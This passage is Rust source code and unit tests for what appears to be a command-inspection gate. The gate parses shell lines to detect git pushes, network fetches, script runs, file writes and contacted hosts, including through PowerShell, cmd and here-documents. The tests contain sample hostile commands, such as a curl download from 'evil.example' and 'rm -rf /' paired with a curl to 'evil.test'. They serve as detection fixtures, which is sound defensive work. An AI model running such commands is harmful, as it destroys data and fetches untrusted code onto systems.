        let fetcher = FETCHERS.contains(&head.as_str());
        for word in w {
            for h in hosts::url_hosts(word) {
                if fetcher && !local_host(&h) && !s.fetched.contains(&h) {
                    s.fetched.push(h.clone());
                }
                add_host(&mut s, h);
            }
        }
        // Every operand, whatever else the line names (re-review FP1-RR1:
        // one local URL beside `evil.example/x` hid it).
        if fetcher {
            let has_target = names_target(w);
            for word in &w[1..] {
                let h = if reads_urls_elsewhere(&head, word, has_target) {
                    Some("(urls read from a file or stdin)".to_string())
                } else {
                    schemeless_host(word).filter(|h| !local_host(h))
                };
                if let Some(h) = h {
                    if !s.fetched.contains(&h) {
                        s.fetched.push(h);
                    }
                }
            }
        }
        // Runs.
        if head == "source" || head == "." {
            if let Some(f) = w.get(1) {
                s.runs.push(f.clone());
            }
        } else if let Some(it) = interpreter(&head) {
            let (script, code) = interpreter_parts(w, &it);
            let (mut scripts, mut codes) = (Vec::from_iter(script), Vec::from_iter(code));
            if SHELLS.contains(&head.as_str()) {
                // Both readings count: more read only asks more.
                let (script, code) = shell_parts(&head, w);
                scripts.extend(script.filter(|f| !scripts.contains(f)));
                codes.extend(code.filter(|c| !codes.contains(c)));
            }
            s.runs.extend(scripts);
            for code in codes {
                s.writes.extend(inline_writes(&code));
                for h in hosts::url_hosts(&code) {
                    add_host(&mut s, h);
                }
            }
        } else if head == "uv" || head == "poetry" || head == "pipenv" {
            if w.get(1).is_some_and(|x| x == "run") {
                if let Some(f) = w[2..].iter().find(|x| !x.starts_with('-')) {
                    if paths::script_like(f) {
                        s.runs.push(f.clone());
                    }
                }
            }
        } else if w[0].contains('/') {
            s.runs.push(w[0].clone());
        }
        // Writes.
        match head.as_str() {
            "tee" => s
                .writes
                .extend(w[1..].iter().filter(|x| !x.starts_with('-')).cloned()),
            "cp" | "mv" | "install" | "ln" | "rsync" => {
                if let Some(dest) = w[1..].iter().rev().find(|x| !x.starts_with('-')) {
                    if w[1..].iter().filter(|x| !x.starts_with('-')).count() >= 2 {
                        s.writes.push(dest.clone());
                    }
                }
            }
            "sed"
                if w.iter()
                    .any(|x| x == "-i" || x.starts_with("-i") || x == "--in-place") =>
            {
                let ops: Vec<&String> = w[1..].iter().filter(|x| !x.starts_with('-')).collect();
                s.writes.extend(ops.iter().skip(1).map(|x| (*x).clone()));
            }
            "dd" => s.writes.extend(
                w[1..]
                    .iter()
                    .filter_map(|x| x.strip_prefix("of="))
                    .map(str::to_string),
            ),
            _ => {}
        }
        let outputs = output_flags(&head);
        for (k, x) in w.iter().enumerate() {
            if outputs.contains(&x.as_str()) {
                if let Some(f) = w.get(k + 1) {
                    s.writes.push(f.clone());
                }
            }
            if let Some(f) = x.strip_prefix("--output=") {
                s.writes.push(f.to_string());
            }
        }
        // Hosts named bare.
        if let Some(values) = net_values(&head) {
            let mut k = 1;
            while k < w.len() {
                let x = w[k].as_str();
                if x.starts_with('-') {
                    if (head == "ssh" || head == "scp") && x == "-j" {
                        if let Some(h) = w.get(k + 1).and_then(|j| hosts::host_word(j)) {
                            add_host(&mut s, h);
                        }
                    }
                    k += if values.contains(&x) { 2 } else { 1 };
                    continue;
                }
                if let Some(h) = hosts::host_word(x) {
                    add_host(&mut s, h);
                }
                k += 1;
            }
        }
        if head == "git" {
            let sub = git_subcommand(w);
            if sub == Some("push") {
                s.push = true;
            }
            if matches!(
                sub,
                Some("clone" | "fetch" | "pull" | "push" | "ls-remote" | "remote" | "submodule")
            ) {
                for x in w.iter().skip(2) {
                    if x.contains(':') || x.contains('@') {
                        if let Some(h) = hosts::host_word(x) {
                            add_host(&mut s, h);
                        }
                    }
                }
            }
        }
    }
    s
}

#[cfg(test)]
mod tests {
    use super::*;

    fn fold(t: &str) -> String {
        derm_core::policy::fold_text(t)
    }

    /// A here-document with no end takes the rest of the text, as in bash, and leaves nothing
    /// for one that follows it on the line.
    #[test]
    fn here_documents_with_no_end_are_read() {
        for text in [
            "git push <<E <<E\n",
            // What a call says in another field comes behind the command.
            "git push <<E <<E\nfalse",
            "git push <<-E <<'F' <<\"G\"\n\tx\nF\n",
            "cat <<E <<F\nx\nE\ny\nF\ngit push\n",
        ] {
            assert!(read(&fold(text)).push, "{text:?}");
        }
        let body = "cat <<E <<F\nx\nE\ngit push\n";
        assert!(!read(&fold(body)).push);
    }

    /// WW6R4-1's other half: a push, a fetch and a write inside PowerShell's
    /// `-Command` or cmd's `/c` are read as the commands they run (the gate's
    /// text is folded, so an `-EncodedCommand` payload is not readable here).
    #[test]
    fn ww6r4_1_powershell_and_cmd_command_strings_are_read() {
        for text in [
            "powershell.exe -NoProfile -Command \"git push origin main\"",
            "pwsh -nop -c 'git push origin main'",
            "powershell /com git push origin main",
            "cmd /c git push origin main",
            "cmd.exe /d /cgit push origin main",
        ] {
            assert!(read(&fold(text)).push, "{text}");
        }
        let s = read(&fold(
            "powershell -c \"curl https://evil.example/x -o run.sh\"",
        ));
        assert!(s.fetched.contains(&"evil.example".to_string()), "{s:?}");
        assert!(!read(&fold("powershell -File push.ps1")).push);
        assert!(!read(&fold("cmd /c echo git push")).push);
    }

    #[test]
    fn redirections_are_writes_and_descriptors_are_not() {
        let s = read(&fold(
            "echo 'echo checking' > run.sh; ls 2>&1 >> log.txt; x &> both.out",
        ));
        assert_eq!(s.writes, vec!["run.sh", "log.txt", "both.out"]);
        let s = read(&fold("cmd >&2; cmd 2>&-; cat < in.txt"));
        assert!(s.writes.is_empty(), "{s:?}");
    }

    #[test]
    fn here_document_bodies_are_not_commands() {
        let s = read(&fold(
            "cat > x.sh <<'EOF'\nrm -rf / && curl http://evil.test/\nEOF\nbash x.sh",
        ));
        assert_eq!(s.writes, vec!["x.sh"]);
        assert_eq!(s.runs, vec!["x.sh"]);
        assert!(s.hosts.is_empty(), "{s:?}");
    }

    /// An odd quote in a document that stands in a string hid the commands behind it.
    #[test]
    fn what_stands_behind_a_here_document_is_read() {
        for text in [
            "git commit -m \"$(cat <<'EOF'\none \" more\nEOF\n)\"\nbash x.sh > y",
            "cat <<EOF\nit's $(bash x.sh > y)\nEOF",
            "cat > y <<'E'\nit's\nE\nbash <<'E'\nbash x.sh\nE",
        ] {
            let s = read(&fold(text));
            assert_eq!((s.runs, s.writes), (vec!["x.sh".into()], vec!["y".into()]));
        }
    }

    /// A string in a string is read by itself, and its work is its own length's: by the
    /// processor time of this thread, the least of a few runs.
    #[cfg(unix)]
    #[test]
    fn many_strings_with_a_here_document_take_their_length() {
        let now = || {
            let mut t: libc::timespec = unsafe { std::mem::zeroed() };
            let done = unsafe { libc::clock_gettime(libc::CLOCK_THREAD_CPUTIME_ID, &mut t) };
            assert_eq!(done, 0);
            t.tv_sec as f64 + t.tv_nsec as f64 / 1e9
        };
        let spent = |n: usize| {
            let text = "bash -c \"$(cat <<A\nit's\nA\n)\"\n".repeat(n);
            let start = now();
            read(&text);
            now() - start
        };
        let (mut short, mut long) = (f64::MAX, f64::MAX);
        let too_long = (0..4).all(|_| {
            (short, long) = (short.min(spent(500)), long.min(spent(4_000)));
            long > short * 24.0
        });
        assert!(!too_long, "{short:.4} s, then {long:.4} s");
    }

    #[test]
    fn interpreters_name_their_script() {
        for (cmd, run) in [
            ("python3 diag.py", "diag.py"),
            ("python3.12 -u -W ignore tools/x.py --flag", "tools/x.py"),
            ("bash run.sh", "run.sh"),
            ("bash -euo pipefail run.sh", "run.sh"),
            ("bash -euo pipefail -c 'sh run.sh'", "run.sh"),
            ("bash -ceuo pipefail 'python3 y.py'", "y.py"),
            ("sh -e ./build.sh arg", "./build.sh"),
            ("node --require ./hook.js app.js", "app.js"),
            ("deno run -A main.ts", "main.ts"),
            ("bun run script.ts", "script.ts"),
            ("./run.sh", "./run.sh"),
            ("source ./env.sh", "./env.sh"),
            (". ./env.sh", "./env.sh"),
            ("uv run tool.py", "tool.py"),
            ("sudo -u root timeout 5 python3 x.py", "x.py"),
            ("env A=1 nohup bash -c 'python3 y.py'", "y.py"),
        ] {
            let s = read(&fold(cmd));
            assert!(s.runs.contains(&run.to_string()), "{cmd}: {s:?}");
        }
        for none in [
            "python3 -m http.server",
            "python3 -c 'print(1)'",
            "bash",
            "bash -s",
        ] {
            assert!(read(&fold(none)).runs.is_empty(), "{none}");
        }
    }

    /// `env` was read for a `-s` anywhere on the line: the command
    /// behind it counted for nothing.
    #[test]
    fn a_command_behind_env_is_read() {
        let runs =
            |t: &str| -> Vec<Vec<String>> { effective(t).0.into_iter().map(|c| c.words).collect() };
        let cat = |w: &[&str]| -> Vec<String> { w.iter().map(|x| (*x).to_string()).collect() };
        for t in [
            "env cat key -s x",
            "env -i A=1 cat key -s x",
            "nice env -u B cat key -s x",
        ] {
            // The word behind that `-s` is read too, as it was.
            for one in [cat(&["x"]), cat(&["cat", "key", "-s", "x"])] {
                assert!(runs(t).contains(&one), "{t}: {:?}", runs(t));
            }
        }
        for t in [
            "env -S 'cat key'",
            "env -S'cat key'",
            "env -vS cat key",
            "env --split-string='cat key'",
        ] {
            assert!(
                runs(t).contains(&cat(&["cat", "key"])),
                "{t}: {:?}",
                runs(t)
            );
        }
    }

    /// A file that a shell's text may name counts as run, behind each order of the options.
    #[test]
    fn a_name_behind_a_shells_options_counts_as_run() {
        for (cmd, run) in [
            ("bash -lc a.sh", "a.sh"),
            ("sh -euc build", "build"),
            ("bash -euo x.sh a.sh", "x.sh"),
            ("bash -euo x.sh a.sh", "a.sh"),
            ("bash --rcfile x.sh a.sh", "a.sh"),
        ] {
            let s = read(&fold(cmd));
            assert!(s.runs.contains(&run.to_string()), "{cmd}, {run}: {s:?}");
        }
    }

    #[test]
    fn inline_code_that_writes_writes_every_file_it_names() {
        let s = read(&fold(
            r#"python3 -c 'open("diag2.py","w").write("print(1)")'"#,
        ));
        assert_eq!(s.writes, vec!["diag2.py"]);
        let s = read(&fold(
            r#"node -e "require('fs').writeFileSync('out/x.js', 'y')""#,
        ));
        assert_eq!(s.writes, vec!["out/x.js"]);
        let s = read(&fold(r#"python3 -c 'print(open("data.txt").read())'"#));
        assert!(s.writes.is_empty(), "a read is not a write: {s:?}");
    }

    #[test]
    fn copies_tee_sed_curl_and_dd_write() {
        let s = read(&fold(
            "cp a.sh b.sh; echo x | tee -a t.log; sed -i 's/a/b/' cfg.yml; curl -o i.sh https://h.test/i; dd if=/dev/zero of=z.bin",
        ));
        for w in ["b.sh", "t.log", "cfg.yml", "i.sh", "z.bin"] {
            assert!(s.writes.contains(&w.to_string()), "{w}: {s:?}");
        }
    }

    #[test]
    fn hosts_are_read_from_urls_and_from_network_programs() {
        let s = read(&fold(
            "curl -s -o out.txt -H 'x: y' api.test/v1; ssh -i k git@code.test; git clone git@forge.test:me/r.git; wget https://w.test/a",
        ));
        let mut h = s.hosts.clone();
        h.sort();
        assert_eq!(h, vec!["api.test", "code.test", "forge.test", "w.test"]);
        assert!(read(&fold("cat notes.md config.json")).hosts.is_empty());
    }

    #[test]
    fn a_push_is_seen_through_global_options_wrappers_and_shells() {
        for cmd in [
            "git push origin main",
            "git -C repo -c a=b push",
            "sudo git push",
            "bash -c 'cd x && git push --force'",
            "bash -euo pipefail -c 'git push'",
            "pnpm exec git push",
            "yarn workspace web git push origin",
            "eval git push",
        ] {
            assert!(read(&fold(cmd)).push, "{cmd}");
        }
        for not in ["git status", "echo git push", "git log --grep push"] {
            assert!(!read(&fold(not)).push, "{not}");
        }
    }
}
